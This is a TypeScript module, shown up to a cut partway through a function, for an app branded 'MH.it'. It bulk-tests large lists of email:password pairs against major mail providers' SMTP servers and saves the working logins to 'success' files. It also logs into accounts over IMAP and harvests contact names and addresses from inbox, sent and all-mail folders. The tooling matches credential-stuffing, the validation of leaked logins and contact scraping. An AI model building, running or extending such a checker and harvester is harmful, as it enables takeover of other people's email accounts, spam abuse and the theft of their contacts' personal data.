import fs from 'fs';
import nodemailer from 'nodemailer';
import path from 'path';
import tls from 'tls';
import { assertPublicSmtpHost } from './sender.ts';
import { addHistoryLog } from './store.ts';
import { dispatchToWindowsBridge } from './system.ts';
import { WORKSPACE_ROOT } from './workspace.ts';

export const REPORTS_SUBDIR = 'MH_it_Reports';
export const WORKSPACE_REPORTS_DIR = path.join(WORKSPACE_ROOT, REPORTS_SUBDIR);

const KNOWN_HOSTS: Record<string, { smtp: string; imap: string }> = {
  'gmail.com': { smtp: 'smtp.gmail.com', imap: 'imap.gmail.com' },
  'googlemail.com': { smtp: 'smtp.gmail.com', imap: 'imap.gmail.com' },
  'outlook.com': { smtp: 'smtp-mail.outlook.com', imap: 'outlook.office365.com' },
  'hotmail.com': { smtp: 'smtp-mail.outlook.com', imap: 'outlook.office365.com' },
  'live.com': { smtp: 'smtp-mail.outlook.com', imap: 'outlook.office365.com' },
  'msn.com': { smtp: 'smtp-mail.outlook.com', imap: 'outlook.office365.com' },
  'office365.com': { smtp: 'smtp.office365.com', imap: 'outlook.office365.com' },
  'yahoo.com': { smtp: 'smtp.mail.yahoo.com', imap: 'imap.mail.yahoo.com' },
  'ymail.com': { smtp: 'smtp.mail.yahoo.com', imap: 'imap.mail.yahoo.com' },
  'zoho.com': { smtp: 'smtp.zoho.com', imap: 'imap.zoho.com' },
  'zohomail.com': { smtp: 'smtp.zoho.com', imap: 'imap.zoho.com' },
  'yandex.com': { smtp: 'smtp.yandex.com', imap: 'imap.yandex.com' },
  'yandex.ru': { smtp: 'smtp.yandex.ru', imap: 'imap.yandex.ru' },
  'icloud.com': { smtp: 'smtp.mail.me.com', imap: 'imap.mail.me.com' },
  'me.com': { smtp: 'smtp.mail.me.com', imap: 'imap.mail.me.com' },
  'aol.com': { smtp: 'smtp.aol.com', imap: 'imap.aol.com' },
  'gmx.com': { smtp: 'mail.gmx.com', imap: 'imap.gmx.com' },
  'gmx.net': { smtp: 'mail.gmx.net', imap: 'imap.gmx.net' },
  'mail.ru': { smtp: 'smtp.mail.ru', imap: 'imap.mail.ru' },
  'naver.com': { smtp: 'smtp.naver.com', imap: 'imap.naver.com' },
  'daum.net': { smtp: 'smtp.daum.net', imap: 'imap.daum.net' },
  'hanmail.net': { smtp: 'smtp.daum.net', imap: 'imap.daum.net' },
  'nate.com': { smtp: 'smtp.nate.com', imap: 'imap.nate.com' },
};

export function resolveHostsForDomain(domain: string): { smtp: string; imap: string } {
  const clean = String(domain || '')
    .trim()
    .toLowerCase();
  if (KNOWN_HOSTS[clean]) {
    return KNOWN_HOSTS[clean];
  }
  return {
    smtp: clean ? `smtp.${clean}` : 'smtp.gmail.com',
    imap: clean ? `imap.${clean}` : 'imap.gmail.com',
  };
}

export interface GeneratedReportFile {
  filename: string;
  relPath: string;
  size: number;
  createdAt: string;
  content?: string;
}

export function ensureReportsDir(): string {
  fs.mkdirSync(WORKSPACE_REPORTS_DIR, { recursive: true });
  return WORKSPACE_REPORTS_DIR;
}

export function csvSafeCell(val: unknown): string {
  let s = val === null || val === undefined ? '' : String(val);
  if (s && ['=', '+', '-', '@', '\t', '\r'].includes(s[0])) {
    s = "'" + s;
  }
  if (s.includes(',') || s.includes('"') || s.includes('\n') || s.includes('\r')) {
    return `"${s.replace(/"/g, '""')}"`;
  }
  return s;
}

function makeTimestamp(): string {
  const d = new Date();
  const pad = (n: number) => String(n).padStart(2, '0');
  return `${d.getFullYear()}${pad(d.getMonth() + 1)}${pad(d.getDate())}_${pad(
    d.getHours()
  )}${pad(d.getMinutes())}${pad(d.getSeconds())}`;
}

export function sanitizeReportFilename(rawName: string): string {
  const base = path.basename(String(rawName || '').trim()).replace(/[^a-zA-Z0-9._\-]/g, '_');
  if (!base || base === '.' || base === '..') {
    throw new Error('Invalid report filename.');
  }
  return base;
}

export async function saveReportFilesToWorkspaceAndDesktop(
  files: Array<{ filename: string; content: string }>,
  mirrorToDesktop = true
): Promise<{
  savedFiles: GeneratedReportFile[];
  desktopMirrored: boolean;
  desktopFolder?: string;
  desktopError?: string;
}> {
  ensureReportsDir();
  const savedFiles: GeneratedReportFile[] = [];

  for (const item of files) {
    const safeName = sanitizeReportFilename(item.filename);
    const fullPath = path.join(WORKSPACE_REPORTS_DIR, safeName);
    fs.writeFileSync(fullPath, item.content, 'utf-8');
    const stat = fs.statSync(fullPath);
    savedFiles.push({
      filename: safeName,
      relPath: `${REPORTS_SUBDIR}/${safeName}`,
      size: stat.size,
      createdAt: stat.mtime.toISOString(),
    });
  }

  let desktopMirrored = false;
  let desktopFolder: string | undefined;
  let desktopError: string | undefined;

  if (mirrorToDesktop && files.length > 0) {
    const bridgeRes = await dispatchToWindowsBridge(
      {
        action: 'save_report_files',
        files: files.map((f) => ({
          filename: sanitizeReportFilename(f.filename),
          content: f.content,
        })),
      },
      10000
    );
    if (bridgeRes.ok && bridgeRes.response) {
      desktopMirrored = true;
      desktopFolder = String(bridgeRes.response.folder || 'Desktop\\mIT_Reports');
    } else {
      desktopError = bridgeRes.error;
    }
  }

  return { savedFiles, desktopMirrored, desktopFolder, desktopError };
}

export function listWorkspaceReportFiles(): GeneratedReportFile[] {
  ensureReportsDir();
  const entries = fs.readdirSync(WORKSPACE_REPORTS_DIR, { withFileTypes: true });
  const out: GeneratedReportFile[] = [];
  for (const entry of entries) {
    if (!entry.isFile()) continue;
    const full = path.join(WORKSPACE_REPORTS_DIR, entry.name);
    try {
      const stat = fs.statSync(full);
      out.push({
        filename: entry.name,
        relPath: `${REPORTS_SUBDIR}/${entry.name}`,
        size: stat.size,
        createdAt: stat.mtime.toISOString(),
      });
    } catch {
      // ignore unreadable entry
    }
  }
  out.sort((a, b) => b.createdAt.localeCompare(a.createdAt));
  return out.slice(0, 100);
}

export function readWorkspaceReportFile(filename: string): { filename: string; content: string } {
  const safeName = sanitizeReportFilename(filename);
  const full = path.join(WORKSPACE_REPORTS_DIR, safeName);
  if (!fs.existsSync(full) || !fs.statSync(full).isFile()) {
    throw new Error('Report file not found.');
  }
  return {
    filename: safeName,
    content: fs.readFileSync(full, 'utf-8'),
  };
}

export function deleteWorkspaceReportFile(filename: string): void {
  const safeName = sanitizeReportFilename(filename);
  const full = path.join(WORKSPACE_REPORTS_DIR, safeName);
  if (fs.existsSync(full) && fs.statSync(full).isFile()) {
    fs.unlinkSync(full);
  }
}

// =====================================================================
// TAB 1: BULK SMTP CHECKER (587 STARTTLS -> 465 SSL -> 2525 STARTTLS)
// =====================================================================

export function parseSmtpLine(line: string): {
  host: string;
  username: string;
  password: string;
  mailFrom: string;
} | null {
  if (!line) return null;
  const s = line.trim();
  if (!s || s.startsWith('#')) return null;

  // Handle colon-separated format: username:password
  if (!s.includes('|') && s.includes(':')) {
    const idx = s.indexOf(':');
    const username = s.slice(0, idx).trim();
    const password = s.slice(idx + 1).trim();
    if (username.includes('@') && password) {
      const domain = username.split('@').pop()?.toLowerCase() || '';
      return {
        host: resolveHostsForDomain(domain).smtp,
        username,
        password,
        mailFrom: username,
      };
    }
    return null;
  }

  if (!s.includes('|')) return null;
  const parts = s.split('|');

  // Trim trailing empty pipe segment: e.g. "username|password|" -> ["username", "password"]
  while (parts.length > 2 && parts[parts.length - 1].trim() === '') {
    parts.pop();
  }

  // Format 2: username|password or username|password| (where first token is an email address)
  if (parts.length === 2 || (parts.length >= 2 && parts[0].includes('@'))) {
    const username = parts[0].trim();
    const password = parts[1].trim();
    const optionalFrom = parts[2]?.trim();
    if (!username.includes('@') || !password) return null;
    const domain = username.split('@').pop()?.toLowerCase() || '';
    return {
      host: resolveHostsForDomain(domain).smtp,
      username,
      password,
      mailFrom: optionalFrom && optionalFrom.includes('@') ? optionalFrom : username,
    };
  }

  // Format 1: host|username|password or host|username|password|from
  if (parts.length < 3) return null;

  let rawHost = parts[0].trim();
  if (rawHost.includes(':') && !rawHost.startsWith('[')) {
    rawHost = rawHost.split(':', 1)[0].trim();
  }
  const host = rawHost;
  const username = parts[1].trim();

  let password = '';
  let mailFrom = '';
  if (parts.length === 3) {
    password = parts[2].trim();
    mailFrom = username.includes('@') ? username : '';
  } else {
    const candidateFrom = parts[parts.length - 1].trim();
    if (candidateFrom.includes('@')) {
      mailFrom = candidateFrom;
      password = parts.slice(2, -1).join('|').trim();
    } else {
      password = parts.slice(2).join('|').trim();
      mailFrom = username.includes('@') ? username : '';
    }
  }

  if (!host || !username || !password || !mailFrom || !mailFrom.includes('@')) {
    return null;
  }
  return { host, username, password, mailFrom };
}

async function trySmtpPort(params: {
  host: string;
  port: number;
  secure: boolean;
  requireTLS: boolean;
  username: string;
  password: string;
  mailFrom: string;
  mailTo: string;
  timeoutMs: number;
  dryRun: boolean;
}): Promise<void> {
  const safeHost = await assertPublicSmtpHost(params.host);
  const transporter = nodemailer.createTransport({
    host: safeHost,
    port: params.port,
    secure: params.secure,
    requireTLS: params.requireTLS,
    name: 'localhost',
    auth: {
      user: params.username,
      pass: params.password,
    },
    connectionTimeout: params.timeoutMs,
    greetingTimeout: params.timeoutMs,
    socketTimeout: params.timeoutMs,
  });

  try {
    await transporter.verify();
    if (!params.dryRun) {
      await transporter.sendMail({
        from: params.mailFrom,
        to: params.mailTo,
        subject: 'MH.it SMTP TEST',
        text: 'This is an automated SMTP test message from MH.it.',
      });
    }
  } finally {
    transporter.close();
  }
}

function isSmtpAuthError(err: unknown): boolean {
  const e = err as { responseCode?: number; code?: string; message?: string };
  if (e?.responseCode === 535 || e?.responseCode === 534 || e?.code === 'EAUTH') {
    return true;
  }
  const msg = String(e?.message || '').toLowerCase();
  return msg.includes('authentication failed') || msg.includes('invalid login') || msg.includes('535 ');
}

export async function testSingleSmtpEntry(params: {
  host: string;
  username: string;
  password: string;
  mailFrom: string;
  mailTo: string;
  timeoutSec: number;
  dryRun: boolean;
}): Promise<{ success: boolean; usedPort: number | null; error: string }> {
  const timeoutMs = Math.max(3, Math.min(60, params.timeoutSec)) * 1000;

  try {
    await trySmtpPort({
      ...params,
      port: 587,
      secure: false,
      requireTLS: true,
      timeoutMs,
    });
    return { success: true, usedPort: 587, error: '' };
  } catch (e587) {
    if (isSmtpAuthError(e587)) {
      return {
        success: false,
        usedPort: 587,
        error: `Authentication error: ${e587 instanceof Error ? e587.message : String(e587)}`,
      };
    }

    try {
      await trySmtpPort({
        ...params,
        port: 465,
        secure: true,
        requireTLS: false,
        timeoutMs,
      });
      return { success: true, usedPort: 465, error: '' };
    } catch (e465) {
      if (isSmtpAuthError(e465)) {
        return {
          success: false,
          usedPort: 465,
          error: `Authentication error: ${e465 instanceof Error ? e465.message : String(e465)}`,
        };
      }

      try {
        await trySmtpPort({
          ...params,
          port: 2525,
          secure: false,
          requireTLS: true,
          timeoutMs,
        });
        return { success: true, usedPort: 2525, error: '' };
      } catch (e2525) {
        if (isSmtpAuthError(e2525)) {
          return {
            success: false,
            usedPort: 2525,
            error: `Authentication error: ${e2525 instanceof Error ? e2525.message : String(e2525)}`,
          };
        }
        const m587 = e587 instanceof Error ? e587.message : String(e587);
        const m465 = e465 instanceof Error ? e465.message : String(e465);
        const m2525 = e2525 instanceof Error ? e2525.message : String(e2525);
        return {
          success: false,
          usedPort: null,
          error: `587: ${m587} | 465: ${m465} | 2525: ${m2525}`,
        };
      }
    }
  }
}

export type BulkSmtpStreamEvent =
  | { type: 'start'; total: number }
  | {
      type: 'result';
      done: number;
      total: number;
      okCount: number;
      failCount: number;
      row: {
        status: 'VALID' | 'FAIL';
        host: string;
        username: string;
        port: number | string;
        solution: string;
        raw: string;
      };
    }
  | {
      type: 'complete';
      aborted: boolean;
      done: number;
      total: number;
      okCount: number;
      failCount: number;
      validRawLines: string[];
      failRawLines: string[];
      savedFiles: GeneratedReportFile[];
      reportPayloads: Array<{ filename: string; content: string }>;
      desktopMirrored: boolean;
      desktopFolder?: string;
      desktopError?: string;
    };

export async function runBulkSmtpCheckStream(params: {
  lines: string[];
  mailTo: string;
  workers: number;
  timeoutSec: number;
  ratePerSec: number;
  dryRun: boolean;
  signal?: AbortSignal;
  onEvent: (event: BulkSmtpStreamEvent) => void;
}): Promise<void> {
  const cleanLines = params.lines
    .map((l) => l.trim())
    .filter((l) => Boolean(l) && !l.startsWith('#'))
    .slice(0, 100000);
  const total = cleanLines.length;
  const workers = Math.max(1, Math.min(20, Number(params.workers) || 6));
  const timeoutSec = Math.max(3, Math.min(60, Number(params.timeoutSec) || 12));
  const rate = Number.isFinite(params.ratePerSec) && params.ratePerSec > 0 ? params.ratePerSec : 0;
  const intervalMs = rate > 0 ? 1000 / rate : 0;

  params.onEvent({ type: 'start', total });

  let nextAllowedTime = Date.now();
  const acquireRateSlot = async () => {
    if (intervalMs <= 0) return;
    const now = Date.now();
    const waitMs = Math.max(0, nextAllowedTime - now);
    nextAllowedTime = Math.max(now, nextAllowedTime) + intervalMs;
    if (waitMs > 0) {
      await new Promise((r) => setTimeout(r, waitMs));
    }
  };

  let cursor = 0;
  let done = 0;
  let okCount = 0;
  let failCount = 0;
  const validRawLines: string[] = [];
  const failRawLines: string[] = [];
  const csvRows: string[] = ['host,username,used_port,success,error,raw_line'];

  const workerLoop = async () => {
    while (true) {
      if (params.signal?.aborted) break;
      const idx = cursor++;
      if (idx >= total) break;
      const rawLine = cleanLines[idx];
      const parsed = parseSmtpLine(rawLine);

      let status: 'VALID' | 'FAIL' = 'FAIL';
      let host = '-';
      let username = '-';
      let port: number | string = '-';
      let solution = 'Bad format (expected host|username|password or username|password|)';

      if (parsed) {
        host = parsed.host;
        username = parsed.username;
        await acquireRateSlot();
        if (params.signal?.aborted) break;

        const res = await testSingleSmtpEntry({
          host: parsed.host,
          username: parsed.username,
          password: parsed.password,
          mailFrom: parsed.mailFrom,
          mailTo: params.mailTo,
          timeoutSec,
          dryRun: params.dryRun,
        });
        port = res.usedPort ?? '-';
        if (res.success) {
          status = 'VALID';
          solution = params.dryRun ? 'Login OK (Dry-Run)' : 'Test Email Sent';
        } else {
          status = 'FAIL';
          solution = res.error || 'Unknown error';
        }
      }

      if (params.signal?.aborted) break;

      done++;
      const isOk = status === 'VALID';
      if (isOk) {
        okCount++;
        validRawLines.push(rawLine);
      } else {
        failCount++;
        failRawLines.push(rawLine);
      }

      csvRows.push(
        [
          csvSafeCell(host),
          csvSafeCell(username),
          port === '-' ? '' : String(port),
          isOk ? 'True' : 'False',
          csvSafeCell(isOk ? '' : solution),
          csvSafeCell(rawLine),
        ].join(',')
      );

      params.onEvent({
        type: 'result',
        done,
        total,
        okCount,
        failCount,
        row: { status, host, username, port, solution, raw: rawLine },
      });
    }
  };

  await Promise.all(
    Array.from({ length: Math.min(workers, Math.max(1, total)) }, () => workerLoop())
  );

  const ts = makeTimestamp();
  const reportPayloads: Array<{ filename: string; content: string }> = [
    { filename: `smtp_results_${ts}.csv`, content: csvRows.join('\n') + '\n' },
    { filename: `smtp_success_${ts}.txt`, content: validRawLines.join('\n') + (validRawLines.length ? '\n' : '') },
    { filename: `smtp_fail_${ts}.txt`, content: failRawLines.join('\n') + (failRawLines.length ? '\n' : '') },
  ];

  const saveRes = await saveReportFilesToWorkspaceAndDesktop(reportPayloads, true);

  addHistoryLog({
    category: 'smtp',
    action: `MH.it Bulk SMTP Check (${okCount}/${done} Valid)`,
    detail: `Saved ${saveRes.savedFiles.length} report file(s) to ${REPORTS_SUBDIR}${
      saveRes.desktopMirrored ? ` & Desktop (${saveRes.desktopFolder})` : ''
    }`,
    status: okCount > 0 ? 'success' : 'warning',
  });

  params.onEvent({
    type: 'complete',
    aborted: Boolean(params.signal?.aborted),
    done,
    total,
    okCount,
    failCount,
    validRawLines,
    failRawLines,
    savedFiles: saveRes.savedFiles,
    reportPayloads,
    desktopMirrored: saveRes.desktopMirrored,
    desktopFolder: saveRes.desktopFolder,
    desktopError: saveRes.desktopError,
  });
}

// =====================================================================
// TAB 2: TEXT EXTRACTOR & REAL IMAP SSL (993) CONTACT EXTRACTOR
// =====================================================================

const EMAIL_REGEX = /[a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}/g;
const NAMED_EMAIL_REGEX =
  /["']?([A-Za-z][A-Za-z0-9 ._\-']{1,60})["']?\s*<\s*([a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,})\s*>/g;
const PHONE_REGEX =
  /(?<!\d)(?:\+?\d{1,3}[\s.\-]?)?(?:\(?\d{2,4}\)?[\s.\-]?)\d{3,4}[\s.\-]?\d{3,4}(?!\d)/g;

export function extractContactsFromRawText(params: {
  rawText: string;
  domainFilter?: string;
  lowercaseEmails?: boolean;
}): {
  emails: string[];
  phones: string[];
  pairs: Array<{ email: string; name: string; domain: string }>;
} {
  const rawText = String(params.rawText || '');
  const filterClean = String(params.domainFilter || '')
    .trim()
    .toLowerCase()
    .replace(/^@+/, '');
  const lowercaseEmails = params.lowercaseEmails !== false;

  const namedMap = new Map<string, string>();
  for (const m of rawText.matchAll(NAMED_EMAIL_REGEX)) {
    const nm = String(m[1] || '')
      .trim()
      .replace(/\s+/g, ' ');
    const emRaw = String(m[2] || '').trim();
    const em = lowercaseEmails ? emRaw.toLowerCase() : emRaw;
    const dom = em.toLowerCase().split('@').pop() || '';
    if (filterClean && !dom.includes(filterClean)) continue;
    if (nm && !namedMap.has(em)) {
      namedMap.set(em, nm);
    }
  }

  const seenEmails = new Set<string>();
  const emails: string[] = [];
  for (const m of rawText.matchAll(EMAIL_REGEX)) {
    const emRaw = String(m[0] || '').trim();
    const em = lowercaseEmails ? emRaw.toLowerCase() : emRaw;
    const dom = em.toLowerCase().split('@').pop() || '';
    if (filterClean && !dom.includes(filterClean)) continue;
    if (!seenEmails.has(em)) {
      seenEmails.add(em);
      emails.push(em);
    }
  }

  const seenPhones = new Set<string>();
  const phones: string[] = [];
  for (const m of rawText.matchAll(PHONE_REGEX)) {
    const cleaned = String(m[0] || '')
      .trim()
      .replace(/\s+/g, ' ');
    const digits = cleaned.replace(/\D/g, '');
    if (digits.length >= 8 && digits.length <= 15 && !seenPhones.has(digits)) {
      seenPhones.add(digits);
      phones.push(cleaned);
    }
  }

  const pairs = emails.map((em) => ({
    email: em,
    name: namedMap.get(em) || '',
    domain: em.includes('@') ? em.split('@').pop() || '' : '',
  }));

  return { emails, phones, pairs };
}

export function parseImapAccountLine(line: string): {
  customHost: string | null;
  email: string;
  password: string;
} | null {
  const s = line.trim();
  if (!s || s.startsWith('#')) return null;

  if (s.includes('|')) {
    const parts = s.split('|');
    while (parts.length > 2 && parts[parts.length - 1].trim() === '') {
      parts.pop();
    }
    if (parts.length === 2 || (parts.length >= 2 && parts[0].includes('@'))) {
      const em = parts[0].trim();
      const pw = parts[1].trim();
      if (em.includes('@') && pw) {
        return { customHost: null, email: em, password: pw };
      }
    } else if (parts.length >= 3) {
      let host = parts[0].trim();
      if (host.includes(':') && !host.startsWith('[')) {
        host = host.split(':', 1)[0].trim();
      }
      const em = parts[1].trim();
      let pw = '';
      if (parts.length >= 4 && parts[parts.length - 1].includes('@')) {
        pw = parts.slice(2, -1).join('|').trim();
      } else {
        pw = parts.slice(2).join('|').trim();
      }
      if (host && em.includes('@') && pw) {
        // If someone supplied smtp.gmail.com as host, map automatically to imap.gmail.com
        const normHost = host.toLowerCase().startsWith('smtp.')
          ? `imap.${host.slice(5)}`
          : host;
        return { customHost: normHost, email: em, password: pw };
      }
    }
  } else if (s.includes(':')) {
    const idx = s.indexOf(':');
    const em = s.slice(0, idx).trim();
    const pw = s.slice(idx + 1).trim();
    if (em.includes('@') && pw) {
      return { customHost: null, email: em, password: pw };
    }
  }
  return null;
}

export function resolveImapCandidates(emailAddr: string, customHost: string | null): string[] {
  const domain = emailAddr.split('@').pop()?.toLowerCase().trim() || '';
  const resolved = resolveHostsForDomain(domain).imap;
  const list: string[] = [];
  if (customHost) {
    list.push(customHost);
    if (customHost.toLowerCase().startsWith('smtp.')) {
      list.push(`imap.${customHost.slice(5)}`);
    }
  }
  if (resolved && !list.includes(resolved)) list.push(resolved);
  for (const fb of [`imap.${domain}`, `mail.${domain}`]) {
    if (domain && !list.includes(fb)) list.push(fb);
  }
  return list;
}

function imapQuote(val: string): string {
  return `"${val.replace(/\\/g, '\\\\').replace(/"/g, '\\"')}"`;
}

function decodeMimeWordsSimple(raw: string): string {
  if (!raw) return '';
  return raw
    .replace(/=\?([^?]+)\?([BQ])\?([^?]*)\?=/gi, (_m, charset: string, enc: string, text: string) => {
      try {
        if (enc.toUpperCase() === 'B') {
          const buf = Buffer.from(text, 'base64');
          return new TextDecoder(charset.toLowerCase() === 'utf8' ? 'utf-8' : charset, {
            fatal: false,
          }).decode(buf);
        }
        const qp = text.replace(/_/g, ' ').replace(/=([0-9A-Fa-f]{2})/g, (_h, hex: string) =>
          String.fromCharCode(parseInt(hex, 16))
        );
        return qp;
      } catch {
        return text;
      }
    })
    .replace(/\s+/g, ' ')
    .trim();
}

function parseAddressesFromHeaderBlock(block: string): Array<{ name: string; email: string }> {
  const unfolded = block.replace(/\r?\n[ \t]+/g, ' ');
  const results: Array<{ name: string; email: string }> = [];
  const headerLines = unfolded
    .split(/\r?\n/)
    .filter((l) => /^(from|to|cc|reply-to):/i.test(l));

  for (const hline of headerLines) {
    const value = hline.replace(/^[^:]+:\s*/, '');
    for (const m of value.matchAll(NAMED_EMAIL_REGEX)) {
      const name = decodeMimeWordsSimple(String(m[1] || ''));
      const em = String(m[2] || '').trim();
      if (em.includes('@')) results.push({ name, email: em });
    }
    for (const m of value.matchAll(EMAIL_REGEX)) {
      const em = String(m[0] || '').trim();
      if (em.includes('@')) results.push({ name: '', email: em });
    }
  }
  return results;
}

class MinimalImapClient {
  private socket: tls.TLSSocket;
  private buffer = Buffer.alloc(0);
  private tagCounter = 0;
  private waitResolve: (() => void) | null = null;
  private closed = false;
  private lastErr: Error | null = null;

  private constructor(socket: tls.TLSSocket) {
    this.socket = socket;
    socket.on('data', (chunk: Buffer) => {
      this.buffer = Buffer.concat([this.buffer, chunk]);
      this.waitResolve?.();
    });
    socket.on('error', (err) => {
      this.lastErr = err;
      this.closed = true;
      this.waitResolve?.();
    });
    socket.on('close', () => {
      this.closed = true;
      this.waitResolve?.();
    });
  }

  static async connect(host: string, port = 993, timeoutMs = 15000): Promise<MinimalImapClient> {
    const safeHost = await assertPublicSmtpHost(host);
    return new Promise((resolve, reject) => {
      let settled = false;
      const sock = tls.connect({
        host: safeHost,
        port,
        servername: safeHost,
        rejectUnauthorized: true,
        timeout: timeoutMs,
      });
      const finishError = (err: Error) => {
        if (settled) return;
        settled = true;
        sock.removeAllListeners('error');
        sock.removeAllListeners('timeout');
        sock.destroy();
        reject(err);
      };
      const onTimeout = () => finishError(new Error('IMAP connection timed out'));
      sock.once('error', finishError);
      sock.once('timeout', onTimeout);
      sock.once('secureConnect', async () => {
        sock.removeListener('error', finishError);
        sock.removeListener('timeout', onTimeout);
        const client = new MinimalImapClient(sock);
        try {
          const greeting = await client.readLine(timeoutMs);
          if (!greeting.startsWith('* OK') && !greeting.startsWith('* PREAUTH')) {
            throw new Error(`Unexpected greeting: ${greeting}`);
          }
          if (!settled) {
            settled = true;
            resolve(client);
          }
        } catch (err) {
          finishError(err instanceof Error ? err : new Error(String(err)));
        }
      });
    });
  }

  private waitForData(timeoutMs: number): Promise<void> {
    if (this.closed) {
      return Promise.reject(this.lastErr || new Error('IMAP connection closed'));
    }
    return new Promise((resolve, reject) => {
      const timer = setTimeout(() => {
        this.waitResolve = null;
        reject(new Error('IMAP read timeout'));
      }, timeoutMs);
      this.waitResolve = () => {
        clearTimeout(timer);
        this.waitResolve = null;
        resolve();
      };
    });
  }

  private async readLine(timeoutMs: number): Promise<string> {
    while (true) {
      const idx = this.buffer.indexOf('\r\n');
      if (idx !== -1) {
        const line = this.buffer.subarray(0, idx).toString('utf-8');
        this.buffer = this.buffer.subarray(idx + 2);
        return line;
      }
      await this.waitForData(timeoutMs);
    }
  }

  private async readExactBytes(count: number, timeoutMs: number): Promise<string> {
    while (this.buffer.length < count) {
      await this.waitForData(timeoutMs);
    }
    const text = this.buffer.subarray(0, count).toString('utf-8');
    this.buffer = this.buffer.subarray(count);
    return text;
  }

  async command(cmdBody: string, timeoutMs = 15000): Promise<{ ok: boolean; statusLine: string; lines: string[]; literals: string[] }> {
    const tag = `M${++this.tagCounter}`;
    this.socket.write(`${tag} ${cmdBody}\r\n`);

    const lines: string[] = [];
    const literals: string[] = [];

    while (true) {
      const line = await this.readLine(timeoutMs);
      if (line.startsWith(`${tag} `)) {
        const rest = line.slice(tag.length + 1);
        const ok = rest.toUpperCase().startsWith('OK');
        return { ok, statusLine: rest, lines, literals };
      }

      lines.push(line);
      const litMatch = line.match(/\{(\d+)\}$/);
      if (litMatch) {
        const litLen = parseInt(litMatch[1], 10);
        if (litLen > 0 && litLen < 2_000_000) {
          const litContent = await this.readExactBytes(litLen, timeoutMs);
          literals.push(litContent);
          await this.readLine(timeoutMs).catch(() => '');
        }
      }
    }
  }

  async close(): Promise<void> {
    try {
      await this.command('LOGOUT', 2500);
    } catch {
      // ignore
    }
    try {
      this.socket.destroy();
    } catch {
      // ignore
    }
  }
}

export interface DetailedImapContact {
  email: string;
  name: string;
  domain: string;
  folder: string;
  uid: number;
}

export async function fetchSingleImapAccountContacts(params: {
  emailAddr: string;
  password: string;
  customHost: string | null;
  folderMode: 'BOTH' | 'INBOX' | 'SENT';
  maxMsgsPerFolder: number;
  timeoutSec: number;
  domainFilter: string;
  lowercaseEmails: boolean;
  lastUid?: number;
  folderUids?: Record<string, number>;
  signal?: AbortSignal;
}): Promise<{
  ok: boolean;
  serverUsed: string;
  detail: string;
  foundCount: number;
  lastUid: number;
  folderUids: Record<string, number>;
  hasMore: boolean;
  pairs: Array<{ email: string; name: string }>;
  detailedContacts: DetailedImapContact[];
}> {
  const candidates = resolveImapCandidates(params.emailAddr, params.customHost);
  const timeoutMs = Math.max(5, Math.min(60, params.timeoutSec)) * 1000;
  let client: MinimalImapClient | null = null;
  let connectedHost = candidates[0] || '-';
  let lastErr = 'Could not connect';
  const nextFolderUids: Record<string, number> = { ...(params.folderUids || {}) };

  for (const host of candidates) {
    if (params.signal?.aborted) {
      return {
        ok: false,
        serverUsed: host,
        detail: 'Cancelled',
        foundCount: 0,
        lastUid: params.lastUid || 0,
        folderUids: nextFolderUids,
        hasMore: false,
        pairs: [],
        detailedContacts: [],
      };
    }
    connectedHost = host;
    try {
      const conn = await MinimalImapClient.connect(host, 993, timeoutMs);
      const loginRes = await conn.command(
        `LOGIN ${imapQuote(params.emailAddr)} ${imapQuote(params.password)}`,
        timeoutMs
      );
      if (!loginRes.ok) {
        await conn.close();
        const st = loginRes.statusLine;
        lastErr = `Auth failed (Wrong password or IMAP disabled): ${st}`;
        continue;
      }
      client = conn;
      break;
    } catch (err) {
      lastErr = `Connection failed: ${err instanceof Error ? err.message : String(err)}`;
    }
  }

  if (!client) {
    return {
      ok: false,
      serverUsed: connectedHost,
      detail: lastErr,
      foundCount: 0,
      lastUid: params.lastUid || 0,
      folderUids: nextFolderUids,
      hasMore: false,
      pairs: [],
      detailedContacts: [],
    };
  }

  const filterClean = params.domainFilter.trim().toLowerCase().replace(/^@+/, '');
  const selfLower = params.emailAddr.trim().toLowerCase();
  const extractedMap = new Map<string, DetailedImapContact>();
  const scannedFolders: string[] = [];
  let totalMsgsScanned = 0;
  let maxUidObserved = Number(params.lastUid || 0);
  let hasMore = false;

  try {
    const folders: string[] = [];
    let discoveredAllMail = '';
    const sentCandidates: string[] = [];

    try {
      const listRes = await client.command('LIST "" "*"', timeoutMs);
      if (listRes.ok) {
        for (const line of listRes.lines) {
          const m = line.match(/^\*\s+LIST\s+\(([^)]*)\)\s+(?:"[^"]*"|NIL)\s+(.+)$/i);
          if (!m) continue;
          const flagsUpper = m[1].toUpperCase();
          let fname = m[2].trim();
          if (fname.startsWith('"') && fname.endsWith('"') && fname.length >= 2) {
            fname = fname.slice(1, -1);
          }
          if (!fname || flagsUpper.includes('\\NOSELECT')) continue;
          if (flagsUpper.includes('\\ALL') || fname.toLowerCase() === '[gmail]/all mail') {
            discoveredAllMail = fname;
          }
          if (
            flagsUpper.includes('\\SENT') ||
            ['sent', 'sent items', 'sent messages', '[gmail]/sent mail', 'inbox.sent'].includes(
              fname.toLowerCase()
            )
          ) {
            if (!sentCandidates.includes(fname)) sentCandidates.push(fname);
          }
        }
      }
    } catch {
      // fallback sent names below
    }

    if (params.folderMode === 'INBOX' || params.folderMode === 'BOTH') {
      folders.push('INBOX');
    }
    if (params.folderMode === 'SENT' || params.folderMode === 'BOTH') {
      const defaults =
        sentCandidates.length > 0
          ? sentCandidates
          : ['[Gmail]/Sent Mail', 'Sent', 'Sent Items', 'INBOX.Sent', 'Sent Messages'];
      for (const cand of defaults.slice(0, 2)) {
        if (!folders.includes(cand)) folders.push(cand);
      }
    }
    if (params.folderMode === 'BOTH' && discoveredAllMail && !folders.includes(discoveredAllMail)) {
      folders.push(discoveredAllMail);
    }

    for (const folder of folders) {
      if (params.signal?.aborted) break;
      try {
        const selRes = await client.command(`EXAMINE ${imapQuote(folder)}`, timeoutMs);
        if (!selRes.ok) continue;
        scannedFolders.push(folder);

        const folderResumeUid =
          typeof nextFolderUids[folder] === 'number'
            ? nextFolderUids[folder]
            : folder === 'INBOX'
            ? Number(params.lastUid || 0)
            : 0;

        const searchCmd =
          folderResumeUid > 0 ? `UID SEARCH UID ${folderResumeUid + 1}:*` : 'UID SEARCH ALL';
        const searchRes = await client.command(searchCmd, timeoutMs);
        if (!searchRes.ok) continue;
        const searchLine = searchRes.lines.find((l) => l.startsWith('* SEARCH'));
        if (!searchLine) continue;

        let uids = searchLine
